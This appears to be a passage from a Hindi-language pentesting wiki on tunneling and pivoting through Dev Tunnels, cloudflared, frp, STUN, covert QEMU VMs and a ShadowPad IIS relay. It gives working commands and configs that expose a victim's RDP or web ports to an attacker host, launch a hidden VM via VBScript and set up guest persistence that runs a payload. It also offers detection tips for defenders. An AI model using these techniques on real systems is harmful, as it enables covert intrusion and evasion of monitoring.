Microsoft Dev Tunnels, Microsoft रिले इन्फ्रास्ट्रक्चर के ज़रिए स्थानीय TCP-आधारित सेवा प्रकाशित कर सकता है। होस्ट CLI आउटबाउंड टनल बनाता है, जबकि `devtunnel connect` क्लाइंट पर होस्ट किए गए पोर्ट को फिर से बनाता है; डिफ़ॉल्ट रूप से टनल के लिए प्रमाणीकरण आवश्यक है, जब तक कि पहुँच नियंत्रण जानबूझकर ढीले न किए जाएँ।<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

यह RDP को `*.devtunnels.ms` के माध्यम से उपलब्ध करा सकता है, बिना परिधि पर कोई नया इनबाउंड लिसनर खोले। इसे `rdp2tcp` जैसे RDP वर्चुअल-चैनल टनल के साथ भी जोड़ा जा सकता है, जिससे RDP सत्र मनमाने TCP ट्रैफ़िक के लिए दूसरे चरण का पिवट बन जाता है।<sup>[[58]](#references)</sup>

खतरे की खोज के लिए, Dev Tunnels CLI के निष्पादन का संबंध `*.devtunnels.ms` पर DNS/TLS ट्रैफ़िक और अप्रत्याशित RDP वर्चुअल-चैनल घटनाओं से जोड़ें। केवल Microsoft के स्वामित्व वाले रिले का उपयोग करने से कोई प्रमाणित टनल सुरक्षित नहीं हो जाती।<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="cloudflared-cloudflare-tunnel"></span>Cloudflared (Cloudflare टनल)

Cloudflare Tunnel का `cloudflared` कनेक्टर आउटबाउंड कनेक्शन स्थापित करता है; प्रकाशित ऐप्लिकेशन HTTP, HTTPS, TCP, SSH और RDP को रूट कर सकते हैं, जबकि क्विक टनल HTTP डेवलपमेंट के लिए बनाए गए हैं।<sup>[[43]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="quick-tunnel-one-liner"></span>क्विक टनल का एक-पंक्ति कमांड

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### <span class="translation-source-anchor" id="socks5-origin-legacy-mode"></span>SOCKS5 ऑरिजिन (लेगेसी मोड)

लेगेसी `--socks5` फ़्लैग `cloudflared` को बताता है कि स्थानीय ऑरिजिन SOCKS5 का उपयोग करता है; यह स्थानीय SOCKS5 लिसनर नहीं बनाता। प्रबंधित टनल के लिए, `originRequest.proxyType: socks` SOCKS5 ऑरिजिन हैंडलिंग कॉन्फ़िगर करता है।<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### <span class="translation-source-anchor" id="persistent-tunnels-with-dns"></span>DNS के साथ स्थायी टनल

स्थानीय रूप से प्रबंधित टनल कॉन्फ़िगरेशन में नीचे दिखाए गए लोअर-केस `tunnel`, `credentials-file` और `url` कीज़ का उपयोग होता है।<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

कनेक्टर शुरू करें:

```bash
cloudflared tunnel run mytunnel
```

कनेक्टर आउटबाउंड कनेक्शन स्थापित करता है और डिफ़ॉल्ट रूप से HTTP/2 पर फ़ॉलबैक के साथ QUIC का इस्तेमाल तय करता है; यह न मानें कि हर डिप्लॉयमेंट TCP/443 का उपयोग करता है। इसे केवल उन्हीं विशेषाधिकारों के साथ चलाएँ जिनकी आपके डिप्लॉयमेंट को आवश्यकता है।<sup>[[43]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="frp-fast-reverse-proxy"></span>FRP (तेज़ रिवर्स प्रॉक्सी)

[`frp`](https://github.com/fatedier/frp) एक Go रिवर्स प्रॉक्सी है, जो **TCP, UDP, HTTP/S, STCP/SUDP, TCPMUX और XTCP** का समर्थन करती है। XTCP P2P होल पंचिंग का उपयोग करता है, जिसकी सफलता NAT पर निर्भर करती है। **v0.53.0** से यह **SSH Tunnel Gateway** के रूप में काम कर सकता है, इसलिए टार्गेट होस्ट `frpc` बाइनरी के बिना, स्टॉक OpenSSH क्लाइंट का उपयोग कर सकता है।<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### <span class="translation-source-anchor" id="classic-reverse-tcp-tunnel"></span>क्लासिक रिवर्स TCP टनल

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### <span class="translation-source-anchor" id="using-the-new-ssh-gateway-no-frpc-binary"></span>नए SSH गेटवे का उपयोग (frpc बाइनरी के बिना)

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

ऊपर दिया गया कमांड स्टॉक OpenSSH क्लाइंट का उपयोग करके पीड़ित के पोर्ट **8080** को **attacker_ip:9000** के रूप में प्रकाशित करता है, जबकि `frps` गेटवे उपलब्ध कराता है।<sup>[[50]](#references)</sup>

## <span class="translation-source-anchor" id="stun-assisted-udp-back-connects"></span>STUN की सहायता से UDP बैक-कनेक्शन

UDP सॉकेट से भेजे गए STUN Binding अनुरोध उसका सर्वर-रिफ्लेक्सिव IP पता और पोर्ट उजागर कर सकते हैं, जबकि आवधिक ट्रैफ़िक NAT बाइंडिंग को सक्रिय रखता है। सार्वजनिक STUN सर्वर मनमाने नियंत्रण पैकेटों के लिए रिले नहीं है।<sup>[[60]](#references)</sup> विश्लेषण किए गए बैक-कनेक्ट डिज़ाइन में एक छोटे नियंत्रण डेटाग्राम के लिए वही UDP सॉकेट बरकरार रखा गया, फिर ट्रिगर मिलने के बाद कमांड प्राप्त करने और निष्पादित करने के लिए *एक अलग आउटबाउंड TCP कनेक्शन* का उपयोग किया गया।<sup>[[59]](#references)</sup>

कंट्रोलर का UDP पैकेट प्राप्त करने के लिए, डिज़ाइन को अब भी कंट्रोलर के साथ मैपिंग साझा करनी होगी और NAT की फ़िल्टरिंग नीति की शर्तें पूरी करनी होंगी। पते या पोर्ट पर निर्भर फ़िल्टरिंग STUN सर्वर से आए जवाब स्वीकार कर सकती है, लेकिन किसी दूसरे एंडपॉइंट से आए पैकेटों को रोक सकती है।<sup>[[60]](#references)[[61]](#references)</sup> विश्लेषित बैकडोर का rendezvous पथ सत्यापित नहीं किया गया था, इसलिए केवल STUN जवाब सफलतापूर्वक मिलने से यह साबित नहीं होता कि उसका नियंत्रण चैनल पहुँच योग्य है।<sup>[[59]](#references)</sup> स्पष्ट rendezvous और relay fallback वाले एक अलग प्रोटोकॉल के लिए, [PPPP कैमरा NAT ट्रैवर्सल](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport) देखें।

## <span class="translation-source-anchor" id="covert-vm-based-tunnels-with-qemu"></span>QEMU-आधारित गुप्त VM टनल

QEMU यूज़र-मोड नेटवर्किंग के लिए वर्चुअल नेटवर्क पर रूट या एडमिनिस्ट्रेटर विशेषाधिकार की आवश्यकता नहीं होती, और `-netdev user,hostfwd=...` TCP, UDP, या UNIX कनेक्शन को होस्ट से गेस्ट तक रीडायरेक्ट करता है।<sup>[[51]](#references)</sup> TrustedSec ने Tiny Core QEMU VM और एक रिवर्स SSH टनल के प्रयास का दस्तावेज़ीकरण किया था। यह ऐसी घटना थी जिसमें होस्ट-केंद्रित EDR गेस्ट के भीतर की गतिविधि को पहचानने से चूक सकता था।<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-one-liner"></span>एक झटपट वन-लाइनर

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• ऊपर दिया गया कमांड **Tiny Core Linux** गेस्ट को 256 MiB गेस्ट मेमोरी और qcow2 डिस्क इमेज के साथ लॉन्च करता है; डिस्क इमेज RAM में मौजूद डिस्क नहीं है।
• Windows होस्ट पर पोर्ट **2222/tcp** को गेस्ट के भीतर **22/tcp** पर पारदर्शी रूप से फ़ॉरवर्ड किया जाता है।  
• हमलावर के नज़रिए से लक्ष्य केवल पोर्ट 2222 को एक्सपोज़ करता है; उस तक पहुँचने वाले किसी भी पैकेट को VM में चल रहा SSH सर्वर संभालता है।

### <span class="translation-source-anchor" id="launching-stealthily-through-vbscript"></span>VBScript के ज़रिए गुप्त रूप से लॉन्च करना

ऊपर उद्धृत घटना में TrustedSec ने VBS द्वारा संचालित QEMU लॉन्च और Tiny Core इमेज देखे थे।<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

`cscript.exe //B update.vbs` के साथ स्क्रिप्ट चलाने पर विंडो छिपी रहती है।<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="in-guest-persistence"></span>गेस्ट के भीतर स्थायित्व

उद्धृत घटना में `/opt/bootlocal.sh` और `/opt/filetool.lst` के ज़रिए स्टेटलेस Tiny Core गेस्ट में स्थायित्व का वर्णन है:<sup>[[1]](#references)</sup>

1. पेलोड को `/opt/123.out` में डालें  
2. `/opt/bootlocal.sh` में जोड़ें:

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. `/opt/filetool.lst` में `home/tc` और `opt` जोड़ें, ताकि शटडाउन पर पेलोड `mydata.tgz` में पैक हो जाए।

### <span class="translation-source-anchor" id="telemetry-considerations"></span>टेलीमेट्री संबंधी विचार

• होस्ट पर QEMU प्रक्रिया, qcow2 इमेज और होस्ट-फ़ॉरवर्ड किया गया कोई भी लिसनर अब भी दिखाई देते हैं।
• केवल होस्ट पर चलने वाले प्रक्रिया स्कैन शायद गेस्ट की प्रक्रियाओं की जाँच न करें, लेकिन वर्चुअलाइज़ेशन से बच निकलने की गारंटी नहीं मिलती; नेटवर्क, QEMU और इमेज टेलीमेट्री अब भी इसका खुलासा कर सकती है।<sup>[[1]](#references)[[51]](#references)</sup>

### <span class="translation-source-anchor" id="defender-tips"></span>डिफ़ेंडर के लिए सुझाव

• उपयोगकर्ता द्वारा लिखे जा सकने वाले पाथ में **अप्रत्याशित QEMU/VirtualBox/KVM बाइनरी** मिलने पर अलर्ट करें।  
• `qemu-system*.exe` से शुरू होने वाले आउटबाउंड कनेक्शन ब्लॉक करें।  
• QEMU लॉन्च के तुरंत बाद बाइंड होने वाले दुर्लभ लिसनिंग पोर्ट (2222, 10022, …) खोजें।

## <span class="translation-source-anchor" id="iishttpsys-relay-nodes-via-httpaddurl-shadowpad"></span>`HttpAddUrl` के ज़रिए IIS/HTTP.sys रिले नोड (ShadowPad)

Check Point के अनुसार, ShadowPad का IIS मॉड्यूल `HttpAddUrl` के ज़रिए URL प्रीफ़िक्स को बाइंड करके समझौता किए गए परिमिति वेब सर्वरों को बैकडोर और रिले नोड में बदल देता है।<sup>[[3]](#references)</sup>

उसी रिपोर्ट में डिफ़ॉल्ट सेटिंग, वाइल्डकार्ड लिसनर, पैकेट डिक्रिप्शन, रिले कतारों और डिबग टेलीमेट्री का विवरण है, जिसका सारांश नीचे दिया गया है।<sup>[[3]](#references)</sup>

* **कॉन्फ़िगरेशन डिफ़ॉल्ट** – यदि मॉड्यूल के JSON कॉन्फ़िगरेशन में मान शामिल न हों, तो यह विश्वसनीय IIS डिफ़ॉल्ट पर लौटता है (`Server: Microsoft-IIS/10.0`, `DocumentRoot: C:\inetpub\wwwroot`, `ErrorPage: C:\inetpub\custerr\en-US\404.htm`)। इस तरह, IIS सही ब्रांडिंग के साथ सामान्य ट्रैफ़िक का जवाब देता है।
* **वाइल्डकार्ड इंटरसेप्शन** – ऑपरेटर URL प्रीफ़िक्स की सेमीकोलन से अलग की गई सूची देते हैं (होस्ट और पाथ में वाइल्डकार्ड)। मॉड्यूल हर प्रविष्टि के लिए `HttpAddUrl` कॉल करता है, इसलिए HTTP.sys मेल खाने वाले अनुरोधों को दुर्भावनापूर्ण हैंडलर तक रूट करता है; मेल न खाने वाले अनुरोध सामान्य IIS व्यवहार पर लौट जाते हैं।
* **पहला पैकेट एन्क्रिप्टेड** – अनुरोध बॉडी के पहले दो बाइट एक कस्टम 32-बिट PRNG के लिए सीड रखते हैं। प्रोटोकॉल पार्सिंग से पहले, इसके बाद के हर बाइट को जनरेट की गई कीस्ट्रीम के साथ XOR किया जाता है:

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **रिले ऑर्केस्ट्रेशन** – यह मॉड्यूल दो सूचियाँ बनाए रखता है: “सर्वर” (अपस्ट्रीम नोड) और “क्लाइंट” (डाउनस्ट्रीम इम्प्लांट)। यदि लगभग 30 सेकंड के भीतर हार्टबीट नहीं आता, तो प्रविष्टियाँ हटा दी जाती हैं। जब दोनों सूचियाँ खाली नहीं होतीं, तो यह पहले स्वस्थ सर्वर को पहले स्वस्थ क्लाइंट के साथ जोड़ता है और उनके सॉकेट के बीच बाइट्स भेजता रहता है, जब तक कि कोई एक पक्ष कनेक्शन बंद न कर दे।
* **डीबग टेलीमेट्री** – वैकल्पिक लॉगिंग प्रत्येक जोड़ी के लिए स्रोत IP, गंतव्य IP और अग्रेषित बाइट्स की कुल संख्या दर्ज करती है। जाँचकर्ताओं ने इन सुरागों का उपयोग कई पीड़ितों में फैले ShadowPad जाल को फिर से बनाने के लिए किया।

---

## <span class="translation-source-anchor" id="other-tools-to-check"></span>जाँचने के लिए अन्य टूल

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [छाया में छिपना: QEMU वर्चुअलाइज़ेशन के ज़रिए गुप्त टनल](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [चेक पॉइंट रिसर्च – ToolShell से पहले: Storm-2603 के पिछले रैंसमवेयर ऑपरेशनों की पड़ताल](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research – Ink Dragon के भीतर: एक गुप्त आक्रामक ऑपरेशन के रिले नेटवर्क और आंतरिक कार्यप्रणाली का खुलासा](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Evil-WinRM README](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Nmap संदर्भ मार्गदर्शिका: फ़ायरवॉल/IDS प्रतिबंधों को बायपास करना](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [OpenBSD ssh मैनुअल](https://man.openbsd.org/ssh)
- [7] [OpenBSD sshd_config मैनुअल](https://man.openbsd.org/sshd_config)
- [8] [OpenSSH 9.6 रिलीज़ नोट्स](https://www.openssh.org/txt/release-9.6)
- [9] [sshuttle README](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit: Metasploit में पिवटिंग](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Metasploit socks_proxy मॉड्यूल दस्तावेज़](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Metasploit autoroute मॉड्यूल दस्तावेज़](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike: SOCKS प्रॉक्सी](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike: रिवर्स पोर्ट फ़ॉरवर्ड](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [reGeorg README](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [Chisel README](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Ligolo-ng क्विकस्टार्ट](https://docs.ligolo.ng/Quickstart/)
- [18] [Ligolo-ng लिस्नर्स](https://docs.ligolo.ng/Listeners/)
- [19] [Ligolo-ng लोकलहोस्ट](https://docs.ligolo.ng/Localhost/)
- [20] [rpivot README](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [socat मैनुअल](https://man7.org/linux/man-pages/man1/socat.1.html)
- [22] [PuTTY Plink मैनुअल](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [PuTTY कमांड-लाइन विकल्प](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [Microsoft netsh interface portproxy कमांड](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [SocksOverRDP README](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
- [26] [Proxifier दस्तावेज़](https://www.proxifier.com/docs/win-v4/)
- [27] [Proxifier प्रॉक्सीकरण नियम](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [OpenVPN 2.7 मैनुअल](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [YARP README](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [iodine README](https://code.kryo.se/iodine/README.html)
- [32] [dnscat2 README](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [dnscat2-powershell README](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [proxychains-ng README](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035: डोमेन नाम - कार्यान्वयन और विनिर्देश](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Hans](https://code.gerade.org/hans/)
- [38] [ptunnel-ng README](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [ngrok एजेंट CLI](https://ngrok.com/docs/agent/cli)
- [40] [ngrok वेब निरीक्षण इंटरफ़ेस](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [ngrok वर्चुअल होस्ट](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [ngrok एजेंट कॉन्फ़िगरेशन v2](https://ngrok.com/docs/agent/config/v2)
- [43] [Cloudflare Tunnel का अवलोकन](https://developers.cloudflare.com/tunnel/)
- [44] [Cloudflare Tunnel के ओरिजिन पैरामीटर](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Cloudflare Tunnel सेटअप](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Cloudflare Tunnel कॉन्फ़िगरेशन फ़ाइल](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Cloudflare Tunnel रन पैरामीटर](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [frp की अवधारणाएँ](https://gofrp.org/en/docs/concepts/)
- [49] [frp XTCP](https://gofrp.org/en/docs/features/xtcp/)
- [50] [frp SSH टनल गेटवे](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [QEMU नेटवर्किंग दस्तावेज़](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [wstunnel README](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [NetSPI BOFScale सोर्स रिपॉज़िटरी](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale: BOF-PE से CDN-फ़्रंटेड Tailnet](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn - Dev Tunnels CLI कमांड](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
- [57] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [NightEagle APT: GhostContainer और टनलिंग](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs - ClingSTUN Linux बैकडोर सार्वजनिक STUN इन्फ्रास्ट्रक्चर का दुरुपयोग करता है](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489 - NAT के लिए सेशन ट्रैवर्सल यूटिलिटीज़ (STUN)](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787 - यूनिकास्ट UDP के लिए NAT व्यवहार संबंधी आवश्यकताएँ](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [Tailcat README](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes - Kothamine मैलवेयर नेटवर्क पहचान से बचने के लिए Tailscale के tailcat का उपयोग करता है](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [Yggstack README](https://github.com/yggdrasil-network/yggstack)
- [65] [Yggdrasil कॉन्फ़िगरेशन: पीयर्स से कनेक्ट करना](https://yggdrasil-network.github.io/configuration.html)
- [66] [Yggdrasil FAQ: गुमनामी और पीयरिंग](https://yggdrasil-network.github.io/faq.html)
- [67] [ESET Research: MythicRatatoskr Yggdrasil-सक्षम बैकडोर](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)
- [68] [चेक पॉइंट रिसर्च - हर चमकती चीज़ सोना नहीं होती](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
